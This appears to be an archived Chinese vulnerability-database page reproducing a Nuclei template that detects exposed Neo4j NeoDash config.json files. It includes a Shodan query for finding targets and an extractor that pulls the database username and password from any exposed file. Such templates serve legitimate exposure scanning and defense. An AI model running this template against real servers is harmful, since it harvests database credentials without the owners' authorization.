---
title: 'neo4j-neodash-config: Neo4j Neodash Config - Exposure'
cve: ''
severity: 中危
type: ''
vendor: neo4j
product: Neo4j
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/neo4j-neodash-config.yaml
biupoc_url: https://poc.biu.life/ti/kG6BaF6Yk-sWzpcF-q9WwtOjGrjHHvK43dmEYcgezcRn4xhk5Rn8XdPIJiwoq-ZqtR1U939vMJfO-SIAAoz_HCyWlA
references:
- https://s4e.io/tools/neo4j-neodash-config-exposure-scanner
- https://neo4j.com/labs/neodash/2.1/developer-guide/configuration/
- https://mygit.osfipin.com/release/164801231
- https://neo4j.com/labs/neodash/
- https://neo4j.com/docs/neodash-commercial/current/administration/configuration/standalone-mode/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/neo4j-neodash-config.yaml
---

# neo4j-neodash-config: Neo4j Neodash Config - Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kG6BaF6Yk-sWzpcF-q9WwtOjGrjHHvK43dmEYcgezcRn4xhk5Rn8XdPIJiwoq-ZqtR1U939vMJfO-SIAAoz_HCyWlA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Neo4j
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Detects the file config.json from Neo4j Neodash web application, it contains information about DB connection with Neo4J.

## PoC

```yaml
id: neo4j-neodash-config

info:
  name: Neo4j Neodash Config - Exposure
  author: icarot
  severity: medium
  description: |
    Detects the file config.json from Neo4j Neodash web application, it contains information about DB connection with Neo4J.
  classification:
    cpe: cpe:2.3:a:neo4j:*:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    verified: true
    vendor: neo4j
    product: neodash
    shodan-query: title:"NeoDash"
  tags: config,exposure,neodash,neo4j,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/config.json"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'standaloneHost'
          - 'standalonePort'
          - 'standaloneDatabase'
        condition: and

      - type: word
        part: header
        words:
          - 'application/json'

      - type: status
        status:
          - 200

    extractors:
      - type: json
        name: config
        part: body
        json:
          - '.standaloneDatabase,.standaloneUsername,.standalonePassword'
# digest: 4a0a0047304502200dcb8881074012a06548cb484f6c6e0a2261349191d1117eefe83c5876c4178c0221009ba92f37e5e341b80bf7e3a9a4033993b1948983eee85c44ed57f04dbf8f94d2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_neo4j-neodash-config-neo4j-neodash-config-exposure.yaml`](../../pocs/2025/2025_neo4j-neodash-config-neo4j-neodash-config-exposure.yaml)


## 参考链接

- https://s4e.io/tools/neo4j-neodash-config-exposure-scanner
- https://neo4j.com/labs/neodash/2.1/developer-guide/configuration/
- https://mygit.osfipin.com/release/164801231
- https://neo4j.com/labs/neodash/
- https://neo4j.com/docs/neodash-commercial/current/administration/configuration/standalone-mode/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/neo4j-neodash-config.yaml
